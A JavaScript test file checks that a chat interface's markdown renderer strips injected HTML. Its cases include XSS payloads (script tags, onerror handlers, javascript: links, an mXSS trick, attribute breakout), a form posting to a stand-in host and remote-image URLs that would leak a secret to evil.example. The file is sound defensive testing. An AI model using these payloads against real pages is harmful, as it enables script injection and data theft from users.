#!/usr/bin/env node
// Tests for the chat UI's HTML safety (renderMarkdown / sanitizeHtml / escapeHtml in ui/chat.js).
// Runs the real code from ui/chat.js with the vendored DOMPurify + marked inside a DOM:
//   - jsdom, if installed (cd tests/js && npm install), or
//   - headless Chromium through Playwright, if installed.
// Exit codes: 0 all passed, 1 a case failed, 3 no DOM backend available (pytest skips).
// Run by tests/test_ui_sanitize.py; can also be run directly: node tests/js/render_markdown.test.js
'use strict';
const fs = require('fs');
const path = require('path');

const ROOT = path.resolve(__dirname, '..', '..');
const read = p => fs.readFileSync(path.join(ROOT, p), 'utf8');

// The render helpers live at the top of chat.js, before the code that touches the page.
function extractRenderCode() {
    const js = read('ui/chat.js');
    const start = js.indexOf('// --- HTML safety');
    const end = js.indexOf('const chatContainer');
    if (start < 0 || end < 0 || end < start) throw new Error('render helpers not found in ui/chat.js');
    return 'var API_KEY = "test-key";\n' + js.slice(start, end) +
        '\nwindow.__lucy = {renderMarkdown, sanitizeHtml, escapeHtml, parseMediaMarkers};\n';
}

// Runs INSIDE the page (browser or jsdom window). Returns [{name, ok, detail}].
function runCases() {
    const L = window.__lucy;
    const results = [];
    const parse = html => { const d = document.createElement('div'); d.innerHTML = html; return d; };
    const check = (name, fn) => {
        try { const r = fn(); results.push({name, ok: r === true, detail: r === true ? '' : String(r)}); }
        catch (e) { results.push({name, ok: false, detail: 'threw: ' + e.message}); }
    };
    const noActive = (html) => {
        const d = parse(html);
        if (d.querySelector('script,iframe,object,embed,form,input,button,textarea,select,svg,math,style,link,meta,base'))
            return 'dangerous element in: ' + html;
        for (const el of d.querySelectorAll('*')) {
            for (const a of el.attributes) {
                if (/^on/i.test(a.name)) return `event handler ${a.name} in: ${html}`;
                if (a.name === 'style') return 'style attribute in: ' + html;
                if (/^\s*(javascript|vbscript|data:text)/i.test(a.value)) return `${a.name}=${a.value} in: ${html}`;
            }
        }
        return true;
    };
    const md = (t, br) => L.renderMarkdown(t, br);

    // --- script and handler injection
    check('script tag removed', () => noActive(md('hi <script>alert(1)</script> there')));
    check('img onerror removed', () => noActive(md('<img src=x onerror=alert(1)>')));
    check('svg onload removed', () => noActive(md('<svg onload=alert(1)><circle/></svg>')));
    check('iframe removed', () => noActive(md('<iframe src="https://evil.example"></iframe>')));
    check('object/embed removed', () => noActive(md('<object data="x.swf"></object><embed src="x">')));
    check('form and inputs removed', () => noActive(md('<form action="https://evil.example"><input name="pw" type="password"><button>Go</button></form>')));
    check('style tag and attribute removed', () => noActive(md('<style>body{display:none}</style><div style="background:url(https://evil.example/x)">x</div>')));
    check('markdown javascript: link neutralised', () => noActive(md('[click me](javascript:alert(1))')));
    check('html javascript: link neutralised', () => noActive(md('<a href="javascript:alert(1)">x</a>')));
    check('data:text/html link neutralised', () => noActive(md('<a href="data:text/html,<script>alert(1)</script>">x</a>')));
    check('mXSS math/style trick', () => noActive(md('<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>')));
    check('user message (line breaks) sanitized too', () => noActive(md('line1\n<img src=x onerror=alert(1)>\nline3', true)));
    check('details/summary keep working', () => { const d = parse(md('<details open><summary>More</summary>body</details>'));
        return d.querySelector('details > summary') ? true : 'details missing'; });

    // --- exfiltration through remote images
    check('markdown remote image blocked', () => {
        const d = parse(md('![x](https://evil.example/leak?d=SECRET)'));
        const img = d.querySelector('img');
        if (img && img.getAttribute('src')) return 'remote src kept: ' + img.getAttribute('src');
        return true;
    });
    check('protocol-relative image blocked', () => {
        const img = parse(md('<img src="//evil.example/x.png">')).querySelector('img');
        return img && img.getAttribute('src') ? 'kept ' + img.getAttribute('src') : true;
    });
    check('srcset dropped', () => {
        const img = parse(md('<img src="/api/file/a.png" srcset="https://evil.example/x.png 2x">')).querySelector('img');
        return img && img.hasAttribute('srcset') ? 'srcset kept' : true;
    });
    check('local image kept, handler dropped', () => {
        const img = parse(md('<img src="/api/file/a.png" onerror="alert(1)">')).querySelector('img');
        if (!img || img.getAttribute('src') !== '/api/file/a.png') return 'local src lost';
        return img.hasAttribute('onerror') ? 'onerror kept' : true;
    });
    check('data:image png allowed', () => {
        const img = parse(md('<img src="data:image/png;base64,iVBORw0KGgo=">')).querySelector('img');
        return img && img.getAttribute('src').startsWith('data:image/png') ? true : 'data image lost';
    });

    // --- UI spoofing
    check('app classes stripped (no fake approval card)', () => {
        const d = parse(md('<div class="approval-card memory-prompt">Approve?</div>'));
        return d.querySelector('[class]') ? 'class kept: ' + d.innerHTML : true;
    });
    check('code language class kept', () => {
        const code = parse(md('```js\nconst a = 1;\n```')).querySelector('pre > code');
        return code && code.className === 'language-js' ? true : 'got ' + (code && code.className);
    });

    // --- links
    check('external link opens safely', () => {
        const a = parse(md('[docs](https://example.com/a)')).querySelector('a');
        if (!a || a.getAttribute('href') !== 'https://example.com/a') return 'href lost';
        if (a.getAttribute('target') !== '_blank') return 'no target';
        return /noopener/.test(a.getAttribute('rel') || '') && /noreferrer/.test(a.getAttribute('rel') || '') ? true : 'rel missing';
    });
    check('local link left alone', () => {
        const a = parse(md('[file](/api/file/x.txt)')).querySelector('a');
        return a && !a.hasAttribute('target') ? true : 'target added to local link';
    });

    // --- normal markdown still works
    check('bold, list and table render', () => {
        const d = parse(md('**bold**\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |'));
        if (!d.querySelector('strong')) return 'no strong';
        if (d.querySelectorAll('li').length !== 2) return 'list wrong';
        return d.querySelector('table td') ? true : 'no table';
    });

    // --- MEDIA markers
    check('MEDIA marker becomes a local image', () => {
        const img = parse(md('Here:\nMEDIA:C:/Users/me/pic.png A caption')).querySelector('img');
        if (!img) return 'no img';
        if (!img.getAttribute('src').startsWith('/api/file/')) return 'src ' + img.getAttribute('src');
        if (img.className !== 'md-media') return 'class ' + img.className;
        return img.getAttribute('title') === 'A caption' ? true : 'caption lost';
    });
    check('MEDIA marker cannot break out of attributes', () => noActive(md('MEDIA:x"onerror="alert(1)".png "><img src=x onerror=alert(2)>')));
    check('MEDIA .pcm is not rendered', () => parse(md('MEDIA:/tmp/a.pcm')).querySelector('img') ? 'pcm rendered' : true);

    // --- legacy and helpers
    check('legacy memory prompt block removed', () => {
        const legacy = 'Hi<div class="memory-prompt" style="x"><span>Save to memory? </span><a href="/api/memory/save?fact=a">Yes</a><button onclick="this.closest(\'.memory-prompt\').remove()">No</button></div>';
        const d = parse(md(legacy));
        return d.querySelector('a[href*="memory/save"]') ? 'legacy link kept' : true;
    });
    check('escapeHtml escapes quotes', () => {
        const out = L.escapeHtml(`"'<>&`);
        return out === '&quot;&#39;&lt;&gt;&amp;' ? true : out;
    });
    check('escapeHtml handles null/undefined/numbers', () =>
        L.escapeHtml(null) === '' && L.escapeHtml(undefined) === '' && L.escapeHtml(5) === '5' ? true : 'bad');

    // --- fail-safe paths
    check('without DOMPurify nothing is HTML', () => {
        const saved = window.DOMPurify;
        try {
            delete window.DOMPurify;
            if (typeof window.DOMPurify !== 'undefined') window.DOMPurify = undefined;
            const out = md('<img src=x onerror=alert(1)> **b**');
            const d = parse(out);
            if (d.querySelector('img')) return 'img rendered without sanitizer';
            return L.sanitizeHtml('<b>x</b>') === null ? true : 'sanitizeHtml did not return null';
        } finally { window.DOMPurify = saved; }
    });
    check('without marked: escaped, basic markdown, still sanitized', () => {
        const saved = window.marked;
        try {
            delete window.marked;
            if (typeof window.marked !== 'undefined') window.marked = undefined;
            const out = md('<img src=x onerror=alert(1)> **bold**\nMEDIA:/a/b.png');
            const d = parse(out);
            const imgs = [...d.querySelectorAll('img')];
            if (imgs.some(i => i.hasAttribute('onerror'))) return 'onerror kept';
            if (imgs.length !== 1 || !imgs[0].getAttribute('src').startsWith('/api/file/')) return 'media image wrong';
            return d.querySelector('strong') ? true : 'no bold';
        } finally { window.marked = saved; }
    });
    return results;
}

async function withJsdom(code) {
    let JSDOM;
    try { ({JSDOM} = require('jsdom')); } catch (e) { return null; }
    const dom = new JSDOM('<!doctype html><html><body></body></html>', {runScripts: 'outside-only'});
    const w = dom.window;
    w.eval(read('ui/vendor/purify.min.js'));
    w.eval(read('ui/vendor/marked.umd.js'));
    w.eval(code);
    w.eval('window.__results = (' + runCases.toString() + ')();');
    return {backend: 'jsdom', results: w.__results};
}

async function withChromium(code) {
    let chromium;
    try { ({chromium} = require('playwright')); } catch (e) { return null; }
    let browser;
    try { browser = await chromium.launch(); } catch (e) { return null; }
    try {
        const page = await browser.newPage();
        const errors = [];
        page.on('pageerror', e => errors.push(e.message));
        await page.setContent('<!doctype html><html><body></body></html>');
        await page.addScriptTag({content: read('ui/vendor/purify.min.js')});
        await page.addScriptTag({content: read('ui/vendor/marked.umd.js')});
        await page.addScriptTag({content: code});
        if (errors.length) throw new Error('page errors: ' + errors.join('; '));
        const results = await page.evaluate('(' + runCases.toString() + ')()');
        return {backend: 'chromium', results};
    } finally { await browser.close(); }
}

(async () => {
    const code = extractRenderCode();
    const want = process.env.LUCY_JS_BACKEND || '';
    let run = null;
    if (want !== 'chromium') run = await withJsdom(code);
    if (!run && want !== 'jsdom') run = await withChromium(code);
    if (!run) {
        console.log('SKIP: no DOM backend (run "npm install" in tests/js for jsdom)');
        process.exit(3);
    }
    let failed = 0;
    for (const r of run.results) {
        if (!r.ok) { failed++; console.log(`FAIL ${r.name}: ${r.detail}`); }
    }
    console.log(`${run.results.length - failed}/${run.results.length} passed (${run.backend})`);
    process.exit(failed ? 1 : 0);
})().catch(e => { console.error(e); process.exit(1); });
